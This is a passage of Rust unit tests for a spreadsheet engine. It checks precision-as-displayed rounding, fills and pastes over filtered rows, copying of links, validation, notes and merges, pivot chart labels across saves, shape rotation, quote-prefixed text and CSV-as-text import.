    assert_eq!((num(&s, "B1"), num(&s, "B2"), num(&s, "B3")), (1.2, 1.2, 120.0));
    // The constant's digits are gone for good; the formula is rounded again from its result.
    s.execute("home.numberFormat", json!({"range": "B1:B2", "code": "0.0000"})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (1.2, 1.2346));
    // Undo brings the unrounded constant back.
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(num(&s, "B1"), 1.23456);
    // Saved with the workbook, and applied on recalculation after reopening.
    reopen(&mut s);
    assert!(s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!(num(&s, "A3"), 2.0);
    // Off: formulas get their full precision back, constants stay rounded.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": false})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A3")), (5.43, 7.0 / 3.0));
}

/// Reformatting a cell a dynamic array spills into rounds that element as displayed: the cell
/// holds no stored value (the spill lives in `Sheet::spill`), so the edit changes only its
/// style, and the anchor must be recalculated for the element to be rounded.
#[test]
fn precision_as_displayed_rounds_a_reformatted_spill_cell() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "F1", "input": "=SEQUENCE(3,1,0.123,0.111)"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    s.execute("cell.set", json!({"cell": "G1", "input": "=SUM(F1:F3)"})).unwrap();
    let (f2, f3) = (0.123 + 0.111, 0.123 + 0.111 * 2.0);
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.123, f2, f3));
    // Formatting a spill destination (the anchor is not in the edit) rounds just that element.
    s.execute("home.numberFormat", json!({"range": "F2", "code": "0.0"})).unwrap();
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.123, 0.2, f3));
    assert_eq!(num(&s, "G1"), 0.123 + 0.2 + f3);
    // A range covering anchor and spill, and a whole column, round every element.
    s.execute("home.numberFormat", json!({"range": "F:F", "code": "0.00"})).unwrap();
    assert_eq!((num(&s, "F1"), num(&s, "F2"), num(&s, "F3")), (0.12, 0.23, 0.35));
    assert_eq!(num(&s, "G1"), 0.12 + 0.23 + 0.35);
    // Formatting a cell that no spill covers changes nothing.
    s.execute("home.numberFormat", json!({"range": "F4", "code": "0.0"})).unwrap();
    assert_eq!(num(&s, "F3"), 0.35);
}
#[test]
fn precision_as_displayed_enable_undoes_in_one_step() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 123.0));
    // One undo brings back the constants and the flag together.
    s.execute("edit.undo", json!({})).unwrap();
    assert!(!s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23456, 1.23456 * 100.0));
}

#[test]
fn precision_as_displayed_applies_in_manual_mode() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("formulas.calculationOptions", json!({"mode": "manual"})).unwrap();
    // Turning it on rounds the values at once, without a calculation.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 123.0));
    // Turning it off recalculates at once too: the formula reads the rounded constant.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": false})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (1.23, 1.23 * 100.0));
}

#[test]
fn precision_as_displayed_on_a_protected_sheet_keeps_locked_constants() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "1.23456"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1:B1", "code": "0.00"})).unwrap();
    s.execute("home.lockCell", json!({"range": "B1", "on": false})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    // Turning the option on is not refused: the locked constant keeps its digits, the unlocked
    // one is rounded.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert!(s.doc().unwrap().wb.calc.precision_as_displayed);
    assert_eq!((num(&s, "A1"), num(&s, "B1"), num(&s, "A2")), (1.23456, 1.23, 1.23456 * 100.0));
    // Reformatting a locked constant, on a sheet that allows formatting, keeps its digits too.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.0"})).unwrap();
    assert_eq!(num(&s, "A1"), 1.23456);
}

#[test]
fn precision_as_displayed_rounds_a_legacy_array_by_each_cell() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B1", "code": "0.00"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B2", "code": "0.0"})).unwrap();
    s.execute("selection.set", json!({"range": "B1:B2"})).unwrap();
    s.execute("cell.set", json!({"input": "=A1:A2/3", "array": true})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (1.0 / 3.0, 2.0 / 3.0));
    // Each element takes the format of the cell it lands in.
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!((num(&s, "B1"), num(&s, "B2")), (0.33, 0.7));
}

#[test]
fn precision_as_displayed_rounds_numbers_written_to_a_new_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [4], [7], [3], [5]]})).unwrap();
    // Histogram output on a new sheet, with the option off, keeps full precision.
    s.execute("data.analysisToolPak", json!({"tool": "histogram", "range": "Sheet1!A1:A6", "cumulative": true, "newSheet": "Raw"})).unwrap();
    let raw: Vec<(CellRef, f64)> = {
        let d = s.doc().unwrap();
        let sh = d.wb.sheet(d.wb.sheet_index("Raw").unwrap()).unwrap();
        sh.cells
            .iter()
            .filter_map(|(c, cell)| match cell.value {
                Value::Number(n) if cell.formula.is_none() => Some((c, n)),
                _ => None,
            })
            .collect()
    };
    s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    s.execute("data.analysisToolPak", json!({"tool": "histogram", "range": "Sheet1!A1:A6", "cumulative": true, "newSheet": "Rounded"})).unwrap();
    let d = s.doc().unwrap();
    let si = d.wb.sheet_index("Rounded").unwrap();
    let sh = d.wb.sheet(si).unwrap();
    let mut prec = gridcraft_calc::DisplayedPrecision::new();
    let mut rounded = 0;
    for (c, n) in &raw {
        let want = prec.round(&d.wb, si, *c, *n);
        assert_eq!(sh.value(*c), Value::Number(want), "{c:?}");
        rounded += usize::from(want != *n);
    }
    // Cumulative shares of six values are sixths, which the percent format rounds.
    assert!(rounded > 0, "the histogram's formatted cells should be rounded");
}

/// #1101: repeating one cell or row down a filtered selection (paste, Ctrl+Enter, Fill Down) skips
/// the rows the filter hides, as in Excel. A taller pasted block goes straight down, and rows
/// hidden by hand are written, also as in Excel (each case measured in Excel for Microsoft 365).
#[test]
fn fills_and_single_row_pastes_skip_filtered_rows() {
    let fresh = s;
    let filtered = || {
        let mut s = fresh();
        let mut rows = vec![json!(["Val", "Tag"])];
        for i in 2..=11 {
            rows.push(json!([format!("v{i}"), if [3, 5, 7, 9].contains(&i) { "hide" } else { "keep" }]));
        }
        s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
        s.execute("range.setValues", json!({"range": "E1", "values": [["X", "W"], ["Y", ""]]})).unwrap();
        s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
        s.execute("data.filter", json!({})).unwrap();
        assert_eq!(s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap()["hiddenRows"], 4);
        s
    };
    let col = |s: &Session, c: &str| -> Vec<Value> { (2..=11).map(|r| v(s, &format!("{c}{r}"))).collect() };
    let skipped =
        |x: &str| -> Vec<Value> { (2..=11).map(|r| Value::from(if [3, 5, 7, 9].contains(&r) { format!("v{r}") } else { x.to_string() })).collect() };

    // One cell pasted over the filtered rows.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), skipped("X"));

    // One row (two cells) pasted over the filtered rows.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:B11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), skipped("X"));
    assert_eq!(v(&s, "B3"), Value::from("hide"));
    assert_eq!(v(&s, "B4"), Value::from("W"));

    // A two-row block is pasted straight down, hidden rows included.
    let mut s = filtered();
    s.execute("edit.copy", json!({"range": "E1:E2"})).unwrap();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(col(&s, "A"), ["X", "Y", "X", "Y", "X", "Y", "X", "Y", "X", "Y"].map(Value::from));

    // Ctrl+Enter.
    let mut s = filtered();
    s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
    s.execute("range.fill", json!({"input": "Z"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("Z"));

    // Fill Down, and a formula filled down still adjusts to the row it lands in.
    let mut s = filtered();
    s.execute("edit.fillDown", json!({"range": "A2:A11"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("v2"));
    s.execute("cell.set", json!({"cell": "C2", "input": "=ROW()"})).unwrap();
    s.execute("edit.fillDown", json!({"range": "C2:C11"})).unwrap();
    assert_eq!(v(&s, "C4"), Value::Number(4.0));
    assert!(v(&s, "C3").is_empty());

    // Fill Up and Fill Right skip them too.
    let mut s = filtered();
    s.execute("edit.fillUp", json!({"range": "A2:A11"})).unwrap();
    assert_eq!(col(&s, "A"), skipped("v11"));
    let mut s = filtered();
    s.execute("range.setValues", json!({"range": "C2", "values": [["c2"], ["c3"], ["c4"]]})).unwrap();
    s.execute("edit.fillRight", json!({"range": "A2:C4"})).unwrap();
    assert_eq!([v(&s, "C2"), v(&s, "C3"), v(&s, "C4")], [Value::from("v2"), Value::from("c3"), Value::from("v4")]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "C4"), Value::from("c4"));

    // Copying the filtered range takes only the rows showing, formulas as their values; a cut
    // still moves every row.
    let mut s = filtered();
    s.execute("cell.set", json!({"cell": "C2", "input": "=ROW()"})).unwrap();
    s.execute("edit.fillDown", json!({"range": "C2:C11"})).unwrap();
    let r = s.execute("edit.copy", json!({"range": "A1:C11"})).unwrap();
    assert_eq!(
        r["text"],
        "Val	Tag	
v2	keep	2
v4	keep	4
v6	keep	6
v8	keep	8
v10	keep	10
v11	keep	11
"
    );
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    let pasted: Vec<Value> = (20..=27).map(|r| v(&s, &format!("H{r}"))).collect();
    assert_eq!(pasted, ["Val", "v2", "v4", "v6", "v8", "v10", "v11"].map(Value::from).into_iter().chain([Value::Empty]).collect::<Vec<_>>());
    assert_eq!(v(&s, "J22"), Value::Number(4.0));
    assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("J22").unwrap()).unwrap().formula.is_none());
    let mut s = filtered();
    s.execute("edit.cut", json!({"range": "A1:B11"})).unwrap();
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    assert_eq!(v(&s, "H22"), Value::from("v3"));

    // Rows hidden by hand (no filter) are written, as in Excel.
    let mut s = fresh();
    s.execute("range.setValues", json!({"range": "A1", "values": [["a"], ["b"], ["c"]]})).unwrap();
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();
    s.execute("selection.set", json!({"range": "A1:A3"})).unwrap();
    s.execute("range.fill", json!({"input": "Z"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::from("Z"));
}

/// A table of ten rows (A1:B11) with a link on every value cell, four of its rows hidden by a
/// filter (3, 5, 7, 9), and a spare corner at E1 to copy from.
fn filtered_rows_with_links() -> Session {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=11 {
        rows.push(json!([format!("v{i}"), if [3, 5, 7, 9].contains(&i) { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [["X"]]})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    for r in 2..=11u32 {
        sh.hyperlinks
            .insert(CellRef::new(r - 1, 0), gridcraft_model::Hyperlink { target: format!("https://example.com/{r}"), tooltip: None, external: true });
    }
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s
}

fn cell_link_target(s: &Session, cell: &str) -> Option<String> {
    s.doc().unwrap().wb.active().unwrap().hyperlinks.get(&CellRef::parse(cell).unwrap()).map(|h| h.target.clone())
}

fn cell_validation(s: &Session, cell: &str) -> Option<String> {
    let c = CellRef::parse(cell).unwrap();
    s.doc().unwrap().wb.active().unwrap().validations.iter().find(|d| d.ranges.iter().any(|r| r.contains(c))).map(|d| d.f1.clone())
}

/// Copying a filtered range packs the rows showing into one block; their links and validation
/// rules travel with them, and those of the hidden rows are left behind.
#[test]
fn filtered_copy_pastes_links_and_validation_of_the_rows_showing_only() {
    let mut s = filtered_rows_with_links();
    for (cell, source) in [("A3", "\"hidden\""), ("A4", "\"showing\""), ("A9", "\"hidden too\"")] {
        s.execute("data.validation", json!({"range": cell, "type": "list", "formula1": source})).unwrap();
    }
    s.execute("edit.copy", json!({"range": "A1:B11"})).unwrap();
    s.execute("edit.paste", json!({"at": "H20"})).unwrap();
    let links: Vec<Option<String>> = (20..=26).map(|r| cell_link_target(&s, &format!("H{r}"))).collect();
    let expected: Vec<Option<String>> =
        [None, Some(2u32), Some(4), Some(6), Some(8), Some(10), Some(11)].iter().map(|n| n.map(|n| format!("https://example.com/{n}"))).collect();
    assert_eq!(links, expected);
    let rules: Vec<Option<String>> = (20..=26).map(|r| cell_validation(&s, &format!("H{r}"))).collect();
    assert_eq!(rules, [None, None, Some("\"showing\"".to_string()), None, None, None, None]);
    // The source keeps its own links and rules where they were.
    assert_eq!(cell_link_target(&s, "A3").as_deref(), Some("https://example.com/3"));
    assert_eq!(cell_validation(&s, "A3").as_deref(), Some("\"hidden\""));
}

/// One cell pasted over a filtered column leaves the rules of the rows the filter hides alone, and
/// does not give them the copied rule, with or without Skip Blanks.
#[test]
fn single_row_paste_over_filtered_rows_leaves_their_validation_alone() {
    for skip_blanks in [false, true] {
        let mut s = filtered_rows_with_links();
        s.execute("data.validation", json!({"range": "E1", "type": "list", "formula1": "\"copied\""})).unwrap();
        s.execute("data.validation", json!({"range": "A2:A5", "type": "list", "formula1": "\"old\""})).unwrap();
        s.execute("edit.copy", json!({"range": "E1"})).unwrap();
        s.execute("selection.set", json!({"range": "A2:A11"})).unwrap();
        s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": skip_blanks})).unwrap();
        let rules: Vec<Option<String>> = (2..=11).map(|r| cell_validation(&s, &format!("A{r}"))).collect();
        let showing = Some("\"copied\"".to_string());
        let old = Some("\"old\"".to_string());
        assert_eq!(
            rules,
            [showing.clone(), old.clone(), showing.clone(), old, showing.clone(), None, showing.clone(), None, showing.clone(), showing],
            "skip blanks: {skip_blanks}"
        );
    }
}

/// Insert Copied Cells after a filtered copy of whole rows makes room for the rows copied, not for
/// the rows that were selected.
#[test]
fn insert_copied_cells_after_a_filtered_row_copy_inserts_only_the_rows_showing() {
    let mut s = filtered_rows_with_links();
    s.execute("cell.set", json!({"cell": "A30", "input": "below"})).unwrap();
    s.execute("edit.copy", json!({"range": "1:11"})).unwrap();
    s.execute("selection.set", json!({"range": "A20"})).unwrap();
    s.execute("home.insertCopiedCells", json!({})).unwrap();
    // Seven rows were copied (the header and six rows showing).
    assert_eq!(v(&s, "A37"), Value::from("below"));
    assert_eq!(v(&s, "A20"), Value::from("Val"));
    assert_eq!(v(&s, "A26"), Value::from("v11"));
    assert_eq!(v(&s, "A27"), Value::Empty);
}

/// Copying a filtered range with many separate runs of rows showing moves each row's note, link and
/// merge with it, and leaves the hidden rows' behind.
#[test]
fn filtered_copy_with_many_runs_moves_notes_and_merges_with_their_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=2001 {
        rows.push(json!([format!("v{i}"), if i % 2 == 1 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    for r in 2..=2001u32 {
        let note = gridcraft_model::Comment {
            author: "a".into(),
            text: format!("note {r}"),
            replies: vec![],
            threaded: false,
            resolved: false,
            visible: false,
            dates: vec![],
            note_box: None,
        };
        sh.comments.insert(CellRef::new(r - 1, 0), note);
    }
    sh.merges.push(gridcraft_core::RangeRef::new(CellRef::new(3, 1), CellRef::new(3, 2)));
    sh.merges.push(gridcraft_core::RangeRef::new(CellRef::new(2, 1), CellRef::new(2, 2)));
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:C2001"})).unwrap();
    s.execute("edit.paste", json!({"at": "H1"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let note = |row: u32| sh.comments.get(&CellRef::new(row - 1, 7)).map(|c| c.text.clone());
    assert_eq!(note(1), None);
    assert_eq!(note(2).as_deref(), Some("note 2"));
    assert_eq!(note(3).as_deref(), Some("note 4"));
    assert_eq!(note(1001).as_deref(), Some("note 2000"));
    assert_eq!(sh.comments.keys().filter(|c| c.col == 7).count(), 1000);
    // Only the merge on a row showing (row 4) came along, packed to the row it landed in (row 3).
    assert!(sh.merges.contains(&gridcraft_core::RangeRef::new(CellRef::new(2, 8), CellRef::new(2, 9))));
    assert_eq!(sh.merges.iter().filter(|m| m.start.col >= 7).count(), 1);
}

#[test]
fn a_multi_level_pivot_chart_draws_one_label_per_point_after_saves() {
    use gridcraft_model::{Anchor, Chart, ChartKind, LegendPos, Series, Workbook};
    // Two levels of row labels in A4:B7, the outer one (country) on the left, as a PivotChart
    // opened from a file keeps them when the innermost column holds its cache.
    let mut wb = Workbook::new();
    let sh = wb.sheet_mut(0).unwrap();
    sh.name = "Graph".into();
    sh.set_value(CellRef::new(2, 2), Value::from("Total"));
    for (i, (outer, inner)) in [("Canada", "Ottawa"), ("", "Toronto"), ("USA", "Boston"), ("", "NYC")].iter().enumerate() {
        let r = 3 + i as u32;
        if !outer.is_empty() {
            sh.set_value(CellRef::new(r, 0), Value::from(*outer));
        }
        sh.set_value(CellRef::new(r, 1), Value::from(*inner));
        sh.set_value(CellRef::new(r, 2), Value::Number(i as f64 + 1.0));
    }
    sh.charts.push(Chart {
        id: 1,
        kind: ChartKind::ColumnClustered,
        anchor: Anchor { cell: CellRef::new(0, 5), width: 480.0, height: 300.0, ..Anchor::default() },
        title: None,
        series: vec![Series {
            name: Some("Graph!$C$3".into()),
            categories: Some("Graph!$A$4:$B$7".into()),
            values: "Graph!$C$4:$C$7".into(),
            innermost_categories: true,
            ..Series::default()
        }],
        legend: LegendPos::Bottom,
        data_labels: false,
        data_table: None,
        gridlines: true,
        style: 2,
        x_title: None,
        y_title: None,
        source: None,
        by_rows: false,
        pivot: Some("Graph!PivotTable1".into()),
        first_slice_angle: 0,
        hole_size: 50,
        axis_number_formats: Default::default(),
        pivot_label_formats: Vec::new(),
        area_style: Default::default(),
        user_shapes: Vec::new(),
    });
    let labels = ["Ottawa", "Toronto", "Boston", "NYC"];
    for _ in 0..2 {
        wb = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&wb).unwrap()).unwrap().0;
        let ch = &wb.sheet(0).unwrap().charts[0];
        let s = &ch.series[0];
        assert_eq!((s.name.as_deref(), s.categories.as_deref(), s.innermost_categories), (Some("Graph!$C$3"), Some("Graph!$A$4:$B$7"), true));
        assert_eq!(gridcraft_chart::resolve(&wb, 0, ch).categories, labels);
    }
}

#[test]
fn object_move_refuses_to_rotate_ink() {
    let mut s = s();
    let id = s.execute("draw.stroke", json!({"points": [[0, 0], [30, 20], [60, 5]]})).unwrap()["shape"].clone();
    assert!(s.execute("object.move", json!({"kind": "shape", "id": id, "rotation": 45})).is_err());
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 0.0);
}

#[test]
fn object_move_rotates_shapes_only() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    s.execute("object.move", json!({"kind": "shape", "id": id, "rotation": -30})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 330.0);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 0.0);
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    let chart = s.execute("insert.chart", json!({"type": "column"})).unwrap()["chart"].clone();
    assert!(s.execute("object.move", json!({"kind": "chart", "id": chart, "rotation": 45})).is_err());
}

#[test]
fn object_move_rotation_respects_sheet_protection() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle", "at": "A1"})).unwrap()["shape"].clone();
    let id_num = id.as_u64().unwrap() as u32;
    let shape_state = |session: &Session| {
        let doc = session.doc().unwrap();
        let shape = doc.wb.active().unwrap().shapes.iter().find(|shape| shape.id == id_num).unwrap();
        (shape.anchor, shape.rotation)
    };

    // Rotation remains available on an unprotected sheet.
    s.execute("object.move", json!({"kind": "shape", "id": id_num, "at": "B2", "rotation": 45})).unwrap();
    let (anchor, rotation) = shape_state(&s);
    assert_eq!(rotation, 45.0);
    assert_eq!(anchor.cell, CellRef::parse("B2").unwrap());
    s.execute("edit.undo", json!({})).unwrap();

    s.execute("review.protectSheet", json!({})).unwrap();
    let before = shape_state(&s);
    let undo_len = s.doc().unwrap().undo.len();

    let result = s.execute("object.move", json!({"kind": "shape", "id": id_num, "at": "C3", "rotation": 90}));
    assert!(result.is_err(), "rotation should be rejected on a protected sheet");
    assert_eq!(shape_state(&s), before, "a rejected rotation leaves the shape unchanged");
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
}

#[test]
fn editing_quote_prefixed_text_keeps_it_text() {
    let mut s = s();
    for (i, input) in ["'00123", "'=1+1", "'TRUE", "''abc"].iter().enumerate() {
        let cell = format!("A{}", i + 1);
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        let at = CellRef::parse(&cell).unwrap();
        let before = v(&s, &cell);
        let edit = {
            let d = s.doc().unwrap();
            crate::display::edit_text(&d.wb, d.wb.active().unwrap(), at)
        };
        assert_eq!(&edit, input, "edit text of {cell}");
        // Committing the editor unchanged leaves the cell as it was.
        s.execute("cell.set", json!({"cell": cell, "input": edit})).unwrap();
        assert_eq!(v(&s, &cell), before, "{cell}");
    }
    // Plain text is shown as typed, without a prefix.
    s.execute("cell.set", json!({"cell": "B1", "input": "hello"})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(crate::display::edit_text(&d.wb, d.wb.active().unwrap(), CellRef::parse("B1").unwrap()), "hello");
}
#[test]
fn csv_as_text_keeps_identifier_columns_as_written() {
    let csv = "gtin,zip,flag,day\n8435392892278,01234,TRUE,2026-03-04\n";
    let open = |s: &mut Session, extra: serde_json::Value| {
        let mut p = json!({"name": "feed.csv", "base64": crate::io::base64_encode(csv.as_bytes())});
        if let (Some(p), Some(extra)) = (p.as_object_mut(), extra.as_object()) {
            p.extend(extra.clone());
        }
        s.execute("file.open", p).unwrap();
    };
    let value = |s: &mut Session, cell: &str| s.execute("cell.get", json!({"cell": cell})).unwrap()["value"].clone();
    // By default fields are typed like typed input: the leading zero is lost and the GTIN is a number.
    let mut s = s();
    open(&mut s, json!({}));
    assert!(value(&mut s, "A2").is_number());
    assert_eq!(value(&mut s, "B2").as_f64(), Some(1234.0));
    // With csvAsText every field stays the text the file holds, and saves back unchanged.
    let mut s = self::s();
    open(&mut s, json!({"csvAsText": true}));
    for (cell, text) in [("A2", "8435392892278"), ("B2", "01234"), ("C2", "TRUE"), ("D2", "2026-03-04")] {
        assert_eq!(value(&mut s, cell), json!(text), "{cell}");
    }
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    assert_eq!(crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap(), csv.replace('\n', "\r\n").as_bytes());
}

fn validation_areas(s: &Session) -> Vec<String> {
    let sh = s.doc().unwrap().wb.active().unwrap();
    let mut out: Vec<String> = sh.validations.iter().map(|dv| dv.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(" ")).collect();
    out.sort();
    out
}

#[test]
fn whole_row_paste_copies_hidden_geometry_and_row_style() {
    use gridcraft_model::{LineInfo, Style};

    for (range, select_rows) in [("3:4", false), ("3:4", true), ("A3:XFD4", false), ("A3:XFD4", true)] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": "A3", "input": "source"})).unwrap();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut bold = Style::default();
        bold.font.bold = true;
        let bold = wb.styles.intern(bold);
        let sh = wb.sheet_mut(0).unwrap();
        for (row, size, hidden, style) in [(2, 44., true, Some(bold)), (3, 62., true, None), (7, 80., false, None), (8, 90., true, Some(bold))] {
            sh.rows.insert(row, LineInfo { size: Some(size), custom: true, hidden, style, ..Default::default() });
        }
        let read = |s: &Session| {
            let sh = s.doc().unwrap().wb.sheet(0).unwrap();
            ([sh.row_height(7), sh.row_height(8)], [sh.style_id(CellRef::new(7, 2)), sh.style_id(CellRef::new(8, 2))])
        };
        s.execute("edit.copy", json!({"range": range})).unwrap();
        if select_rows {
            s.execute("selection.set", json!({"range": "8:9"})).unwrap();
        }
        s.execute("edit.paste", if select_rows { json!({}) } else { json!({"at": "A8"}) }).unwrap();
        assert_eq!(v(&s, "A8"), Value::from("source"));
        assert_eq!(read(&s), ([0., 0.], [bold, Default::default()]));
        s.execute("edit.undo", json!({})).unwrap();
        assert_eq!(read(&s), ([80., 0.], [Default::default(), bold]));
        s.execute("edit.redo", json!({})).unwrap();
        assert_eq!(read(&s), ([0., 0.], [bold, Default::default()]));
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        assert_eq!(sh.row_height(2), 0.);
        assert_eq!(sh.style_id(CellRef::new(2, 2)), bold);
    }
}

#[test]
fn whole_column_paste_copies_hidden_geometry_and_cell_style_to_another_sheet() {
    use gridcraft_model::{LineInfo, Style};

    for (range, select_cols) in [("C:D", false), ("C:D", true), ("C1:D1048576", false), ("C1:D1048576", true)] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": "C1", "input": "source"})).unwrap();
        s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let mut bold = Style::default();
        bold.font.bold = true;
        let bold = wb.styles.intern(bold);
        let source = wb.sheet_index("Sheet1").unwrap();
        let target = wb.sheet_index("Destination").unwrap();
        let sh = wb.sheet_mut(source).unwrap();
        sh.set_style(CellRef::new(0, 2), bold);
        for (col, size) in [(2, 123.), (3, 234.)] {
            sh.cols.insert(col, LineInfo { size: Some(size), hidden: true, ..Default::default() });
        }
        let sh = wb.sheet_mut(target).unwrap();
        sh.cols.insert(7, LineInfo { size: Some(45.), ..Default::default() });
        sh.cols.insert(8, LineInfo { size: Some(67.), hidden: true, ..Default::default() });
        s.execute("edit.copy", json!({"sheet": "Sheet1", "range": range})).unwrap();
        s.execute("sheet.activate", json!({"sheet": "Destination"})).unwrap();
        if select_cols {
            s.execute("selection.set", json!({"range": "H:I"})).unwrap();
        }
        s.execute("edit.paste", if select_cols { json!({}) } else { json!({"at": "H1"}) }).unwrap();
        assert_eq!(v(&s, "H1"), Value::from("source"));
        let wb = &s.doc().unwrap().wb;
        let sh = wb.sheet(target).unwrap();
        assert_eq!(sh.style_id(CellRef::new(0, 7)), bold);
        assert_eq!([sh.col_width(7), sh.col_width(8)], [0., 0.]);
        assert_eq!(wb.sheet(source).unwrap().col_width(2), 0.);
    }
}

#[test]
fn whole_column_copy_transfers_style_without_stored_cells() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
